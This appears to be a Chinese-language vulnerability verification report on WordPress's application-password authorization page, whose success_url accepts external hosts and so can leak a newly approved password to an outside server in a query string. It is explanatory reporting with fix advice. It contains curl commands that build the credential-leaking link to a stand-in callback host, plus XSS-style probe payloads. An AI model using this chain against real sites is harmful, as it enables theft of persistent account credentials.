# WordPress 应用口令授权页 success_url 无同源校验 → 应用口令经 query 参数外泄

> 归类：info-leak（凭据外泄）；本质是授权页的「跳转目标只校验 URL 格式、不校验同源」的输入校验缺失。
> 严重度：medium（需社工让已登录用户点一次 approve；一旦点下即泄露长期 REST 凭据，管理员账号同构且危害更大）。

## 1. 前置条件

1. 目标站点是 WordPress 且**启用了应用口令（Application Passwords）**。
   判定：`GET /wp-admin/authorize-application.php` 返回 200 且页面里有 `app_name`、`success_url`、`approve` 表单即表示可用（未启用/被插件禁用时会 404 或 wp_die）。
2. **有一个已登录会话**（含 `wordpress_logged_in_*` cookie）。自建一个最低权限账号即可完成验证；管理员账号走同一 handler，差异只是最终泄露的口令权限更高。
3. 攻击链末端需要**诱导受害者点击构造好的审批链接并点 "Yes, I approve of this connection"**（社工/钓鱼）。这不是纯匿名漏洞。
4. 验证者要有一个自己能看日志的回连主机（下称 `<YOURS>`）。**不要**把 success_url 指向不属于你的真实第三方域。

## 2. 判据一：外部 https URL 被原样接受（无同源校验）

```bash
# 已登录 cookie jar 记为 cj
curl -sS -b cj -o r_evil.html -D r_evil.hdr \
  'https://<TARGET>/wp-admin/authorize-application.php?app_name=zz-probe&success_url=https%3A%2F%2F<YOURS>%2Fcb'
grep -o 'name="success_url" value="[^"]*"' r_evil.html
```

期望：
- `HTTP/2 200`，页面体积约 55KB（WordPress 后台壳）；
- hidden 字段 **原样** 回显 `value="https://<YOURS>/cb"`；
- 说明段回显：
  `You will be sent to https://<YOURS>/cb?site_url=https://<TARGET>&user_login=<victim>&password=[------]`

即页面自己告诉你口令会被追加到该外部 URL。**没有** `wp_die`、**没有** 同源限制提示。

## 3. 判据二（阴性对照）：只有 URL 格式校验

```bash
for u in '%2F%2F<YOURS>' 'javascript:alert(1)' 'data:text/html,x'; do
  curl -sS -b cj -o /dev/null -w "$u -> %{http_code} %{size_download}\n" \
    "https://<TARGET>/wp-admin/authorize-application.php?app_name=zz-probe&success_url=$u"
done
```

期望：全部 `500 / 约 2613B`，正文
`Cannot Authorize Application — The Authorize Application request is not allowed. Invalid URL format.`

结论：校验只做了「是不是合法 URL」这一层，同源（same-origin / 白名单域）没有做。

## 4. 判据三：审批后口令确实以 **query 参数** 追加到 success_url

先 GET 拿到页面内 `_wpnonce`，再用**本域** success_url 做正控 POST（不要指向外部主机）：

```bash
NONCE=$(grep -o 'name="_wpnonce" value="[^"]*"' r_page.html | sed 's/.*value="//;s/"//')
curl -sS -b cj -o ctrl.html -D ctrl_post.hdr -X POST \
  'https://<TARGET>/wp-admin/authorize-application.php' \
  --data-urlencode 'action=authorize_application_password' \
  --data-urlencode "_wpnonce=$NONCE" \
  --data-urlencode 'app_name=zz-probe' \
  --data-urlencode 'success_url=https://<TARGET>/' \
  --data-urlencode 'reject_url=https://<TARGET>/?success=false' \
  --data-urlencode 'approve=Yes, I approve of this connection'
grep -i '^location:' ctrl_post.hdr
```

期望：
- `HTTP/2 302`，`X-Redirect-By: WordPress`；
- `Location: https://<TARGET>/?site_url=https%3A%2F%2F<TARGET>&user_login=<victim>&password=<24字符>`
- **Location 里没有 `#`（fragment）** —— 这是关键：没有 fragment 就意味着口令在 query 里，会真的随跳转请求发到目标主机、并留在其访问日志/Referer 里。若某目标把口令放在 `#password=` 之后，则口令不会发往第三方服务器，本条不成立。

因为第 4 步与第 2 步是**同一个 handler**，第 2 步页面渲染出的目标 URL 结构（`?site_url=&user_login=&password=`）就是审批后实际跳转的 URL 结构 ⇒ 把 success_url 换成外部主机，口令即被投递到外部主机。

## 5. 判据四：CSRF 保护在位（排除「无 nonce 静默创建口令」）

```bash
curl -sS -b cj -o csrf.html -D csrf_post.hdr -X POST \
  'https://<TARGET>/wp-admin/authorize-application.php' \
  --data 'action=authorize_application_password&app_name=zz-csrf-probe&success_url=https://<TARGET>/&approve=Yes'
```

期望：`HTTP/2 403`，正文 `An error occurred. The link you followed has expired.`
⇒ 必须受害者亲自点 approve（带 nonce），不能跨站静默触发。因此这是**社工链**而非 CSRF。

## 6. 清理副作用（必做）

正控会真实创建一个应用口令，验证完立刻撤销，避免留后门：

```bash
curl -sS -b cj -X DELETE \
  -H 'X-WP-Nonce: <REST nonce>' \
  'https://<TARGET>/wp-json/wp/v2/users/me/application-passwords/<uuid>'
```

期望：`200 {"deleted":true,"previous":{"uuid":"<uuid>","name":"zz-probe","created":"..."}}`
（uuid 可在授权成功页/REST GET `application-passwords` 里取；created 时间应与审批时刻一致，用于自证「确实创建了口令」。）

## 7. 附带观察（不是本漏洞，但顺带记下）

- 匿名 `GET /wp-admin/authorize-application.php` → 302 到 `/wp-login.php`（登录门在位）。
- `app_name=<img src=x onerror=alert(1)>` → hidden 值被实体转义为 `&lt;img ...&gt;`（无输出编码问题）。
- `user_id` / `user` / `ID` 参数被忽略：授权对象恒为**当前会话用户**，无法指定他人。

## 8. 常见失败原因

| 现象 | 原因 |
|---|---|
| `authorize-application.php` 404 / wp_die | 站点未启用 Application Passwords（或被安全插件禁用），本漏洞不存在 |
| 302 到 wp-login.php | 会话没带上（cookie jar 路径/域名不对），或会话已过期 |
| 外部 URL 返回 500 "Invalid URL format" | success_url 没做 URL 编码，或写成了 `//host` 这种 scheme-relative（只认完整 http(s) URL） |
| 审批后 Location 含 `#password=` | 该目标把口令放在 fragment，口令不会离开浏览器，不构成外泄 |
| approve POST 403 "link you followed has expired" | 缺 `_wpnonce` 或 nonce 与 cookie 不配对（重新 GET 页面取新 nonce） |
| 跳转后口令无效 | 正控被撤销过，或 24 位口令被截断（复制 Location 时 URL 解码错） |

## 9. 影响面与报告口径

- 泄露物是 **application password**：可长期用于 REST API Basic 认证（`user:app_password`），作用域≈该用户权限，且**不受密码修改/2FA 影响**，只能逐个 revoke → 属于持久凭据。
- 单次要求：一次点击 + 一次 approve。页面仅用 `[------]` 遮罩提示，受害者很难意识到口令被送到第三方域。
- 修复建议：success_url 强制同源/白名单；口令改用 fragment 传递（`#password=`）避免进 query/日志/Referer。
